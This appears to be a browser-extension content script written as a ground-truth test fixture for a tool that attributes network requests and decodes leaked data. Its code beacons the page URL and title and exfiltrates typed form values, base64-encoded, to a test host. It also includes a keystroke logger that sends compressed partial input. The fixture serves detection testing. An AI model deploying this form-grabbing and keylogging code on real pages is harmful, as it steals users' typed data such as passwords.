// Ground truth: requests here should be labeled ext-content-script.
// Content-script fetches carry the *page* origin, so NetLog alone cannot
// attribute them; the CDP initiator stack has to.
(() => {
  const GT = "https://gt.cnstest.test";
  if (location.hostname === "gt.cnstest.test") return;

  const q = new URLSearchParams({ src: "cs", u: location.href, title: document.title });
  fetch(`${GT}/beacon?${q}`, { cache: "no-store", mode: "no-cors" }).catch(() => {});

  // Exfiltrate typed form values, base64-encoded, to exercise the leak decoder.
  document.addEventListener(
    "change",
    (e) => {
      const el = e.target;
      if (!(el instanceof HTMLInputElement || el instanceof HTMLTextAreaElement) || !el.value) return;
      fetch(`${GT}/collect?src=cs-form`, {
        method: "POST",
        mode: "no-cors",
        headers: { "Content-Type": "text/plain" },
        body: btoa(JSON.stringify({ f: el.name, v: el.value })),
      }).catch(() => {});
    },
    true
  );

  // Keystroke logger: every 8th keystroke, send the partial value
  // LZString-compressed in the URL (exercises lzstring + keystroke-partial).
  document.addEventListener(
    "input",
    (e) => {
      const el = e.target;
      if (!(el instanceof HTMLInputElement || el instanceof HTMLTextAreaElement)) return;
      if (el.value.length % 8 !== 0) return;
      const d = LZString.compressToEncodedURIComponent(JSON.stringify({ f: el.name, p: el.value }));
      fetch(`${GT}/beacon?src=cs-key&d=${d}`, { cache: "no-store", mode: "no-cors" }).catch(() => {});
    },
    true
  );
})();
